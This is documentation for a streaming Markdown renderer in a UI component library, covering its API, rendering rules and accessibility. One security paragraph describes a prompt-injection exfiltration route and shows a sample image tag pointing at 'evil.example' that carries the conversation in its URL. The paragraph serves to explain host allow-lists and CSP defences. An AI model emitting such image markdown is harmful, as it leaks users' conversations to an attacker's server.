# Markdown

Renders Markdown text, the way a model writes its answers. It covers what chat answers use: paragraphs, headings, emphasis, strong and struck-through text, inline code, code blocks, ordered, unordered and task lists (nested), blockquotes, links, images, horizontal rules, tables and line breaks.

It is built for streaming. Pass the text as an accessor and it follows the text as it grows. The end of the text is read as if it were closed: `**bold` is already bold, `` `code `` is already code, `[a link](htt` shows the link's text, and an open code fence is a code block. A marker with nothing after it yet, such as `**` or `[`, is held back. So the reader never sees raw syntax flash by. The blocks that are already written keep their nodes while the next one streams in: a selection or a copy button in them is not reset.

The text is never read as HTML. Every piece of it is escaped, and HTML written in the Markdown is shown as text. A link keeps its URL only for `http:`, `https:`, `mailto:` and relative URLs; an image only for `http:`, `https:` and relative URLs. Any other URL, such as `javascript:` or `data:`, leaves the text alone, with no link. No `style` attribute is set, so it works under a strict Content-Security-Policy.

An image loads as soon as it is shown, with no click, and the text is often a model's answer: after a prompt injection, a model can write `![](https://evil.example/?q=<the conversation>)` and the browser sends it. By default any `http:` or `https:` image and link is kept, as in Streamdown. When the text is not trusted, name the hosts it may use with `allowedImagePrefixes` and `allowedLinkPrefixes` (a refused image shows its alt text, a refused link its text), or set a CSP `img-src` for the page. Images are always loaded with `referrerpolicy="no-referrer"`, so the image host does not learn the page's URL.

shadcn's Markdown wraps Vercel's Streamdown. nebula takes no dependency, so the parser is its own; the look is Streamdown's.

```sh
ream nebula:add markdown
```

Molecule · `molecules/Markdown.ts` · [CodeBlock](/en/nebula/components/code-block)

## Usage

<Demo name="markdown" :min-height="900" />

```ts
import { html, signal } from '@c9up/aurora'
import { Button, Markdown } from '@c9up/nebula'

const markdown = `## Getting started

Markdown lets you write formatted text with a simple syntax.

### Features

- **Bold** and *italic* text
- [Links](https://example.com) and \`inline code\`
- Ordered and unordered lists
- Tables, blockquotes, and code blocks

| Syntax | Result |
| --- | --- |
| \`**bold**\` | **bold** |
| \`*italic*\` | *italic* |
| \`\`code\`\` | \`code\` |

How about a quote? How does this look?

> The best way to learn markdown is to write it. Lorem ipsum dolor sit amet consectetur adipisicing elit. Quisquam, quos.

Now let's try a code block. It should have line numbers and a copy button.

\`\`\`tsx
export function Greeting({ name }: { name: string }) {
  return <p>Hello, {name}!</p>
}
\`\`\`

If you need syntax highlighting, pass a \`highlight\` function to the \`Markdown\` component.
`

// "Stream it" writes the text again, one word every 25 ms.
const words = markdown.split(/(?<=\s)/)
const shown = signal(words.length)
const busy = (): boolean => shown() < words.length
let timer: ReturnType<typeof setTimeout> | undefined
const tick = (): void => {
  shown(shown() + 1)
  timer = busy() ? setTimeout(tick, 25) : undefined
}
const stream = (): void => {
  clearTimeout(timer)
  shown(0)
  timer = setTimeout(tick, 25)
}

html`<div class="flex w-full max-w-md flex-col gap-4">
  ${Markdown({ children: () => words.slice(0, shown()).join('') })}
  ${Button({ variant: 'outline', size: 'sm', class: 'self-start', disabled: busy, onClick: stream, children: 'Stream it' })}
</div>`
```

## Examples

### In a message

Render the assistant's reply through Markdown, and keep the person's messages as plain text — see [Message](/en/nebula/components/message#a-reply-in-markdown). The [Chat](/en/nebula/components/chat) demo streams its replies this way, and [Reasoning](/en/nebula/components/reasoning) renders the model's thinking with it.

### Syntax highlighting

There is no highlighting in the component. `highlight` receives each code block and its language and returns one `Child` per line, as [CodeBlock](/en/nebula/components/code-block#lines-from-your-highlighter)'s `lines`. Build the tokens as templates, never as HTML text. Return `undefined` to keep a block plain:

```ts
import { html } from '@c9up/aurora'
import { Markdown } from '@c9up/nebula'

Markdown({
  children: answer,
  highlight: (code, language) =>
    language === 'ts' ? code.split('\n').map((line) => html`<span class="text-sky-600">${line}</span>`) : undefined,
})
```

`highlight` runs again on each change of a block that is still streaming, so keep it synchronous and quick.

### Static text

Text that is not streaming can be a plain string. If a lone `**` at its end must stay as written, turn the closing off:

```ts
Markdown({ children: 'Footnotes are marked with **', parseIncompleteMarkdown: false })
```

### Reading the tree

`parseMarkdown(text)` returns the blocks, with their inline text as written. `parseMarkdownInline(text, { incomplete })` returns the inline content of one block. Both are what the component renders, for a test or a renderer of your own.

## API

### Markdown

| Prop | Type | Default | Description |
|---|---|---|---|
| `children` | `Reactive<string>` | — | Required. The Markdown, as it streams. |
| `parseIncompleteMarkdown` | `boolean` | `true` | Reads the end of the text as if it were closed, and holds back a marker with nothing after it. |
| `highlight` | `(code: string, language: string) => readonly Child[] \| undefined` | — | Colours a code block: one `Child` per line. |
| `newTabLabel` | `string` | `' (opens in a new tab)'` | Read by screen readers after the text of an external link. |
| `copyLabel` | `string` | `'Copy'` | The copy button's name. |
| `copiedLabel` | `string` | `'Copied'` | Its name once copied, also announced. |
| `allowedImagePrefixes` | `readonly string[]` | `['*']` | The URL prefixes an image may come from, such as `'https://cdn.example.com/'`, or `'/'` for the site's relative URLs. Matched on the resolved URL: same origin, then whole path segments. `'*'` allows any. |
| `allowedLinkPrefixes` | `readonly string[]` | `['*']` | The same, for links. `mailto:` links are not concerned. |
| `defaultOrigin` | `string` | — | What relative URLs and prefixes are resolved against. |
| `class` | `Reactive<string>` | — | Merged last. |
| `id` | `string` | — | The root's `id`. |

### What it renders

| Markdown | Element |
|---|---|
| Heading (`#` to `######`, or underlined with `=` or `-`) | `<h1>` to `<h6>` |
| Paragraph | `<p>` |
| `**strong**`, `*emphasis*`, `~~struck~~` | `<strong>`, `<em>`, `<del>` |
| `` `code` `` | `<code data-slot="markdown-inline-code">` |
| Code block (fenced, or indented by four spaces) | a [CodeBlock](/en/nebula/components/code-block) with numbered lines and a copy button, in a `<div data-slot="markdown-code">` with `data-language` |
| List, task list | `<ul>` / `<ol start>`, with a disabled checkbox per task |
| `> quote` | `<blockquote>` |
| `---` | `<hr>` |
| Table | a `<table>` in a `<div data-slot="markdown-table">`, the columns aligned by `:` |
| `[text](url "title")`, `<url>`, a bare `https://` or `www.` URL | `<a data-slot="markdown-link">` |
| `![alt](src)` | `<img>` in a `<span data-slot="markdown-image">` |
| Two spaces or `\` at the end of a line | `<br>` |

While it streams, the part still open carries `data-incomplete`: a code block whose fence is not closed, a link with no URL yet (no `href`), an image with no source yet (a placeholder).

### parseMarkdown, parseMarkdownInline

`parseMarkdown(text: string): MarkdownBlock[]`

`parseMarkdownInline(text: string, options?: { incomplete?: boolean }): MarkdownInline[]`

## Accessibility

The text keeps its structure: real headings, lists, quotes and tables, so a screen reader can move through them. A link that opens a new tab says so after its text, in a visually hidden span, and gets `rel="noopener noreferrer"`. A relative link stays in the tab. A link still being written has no `href`, so it is not a link yet and cannot be focused. A task's checkbox is disabled: it shows a state, it is not a control.

The code blocks are [CodeBlock](/en/nebula/components/code-block#accessibility)s: the code can be reached with <kbd>Tab</kbd> and scrolled with the arrow keys, and the copy button announces the copy. While the fence is open, the button is disabled.

The component is not a live region. In a chat, the reply sits in the [MessageScroller](/en/nebula/components/message-scroller)'s log, which tells screen readers that it is being written.
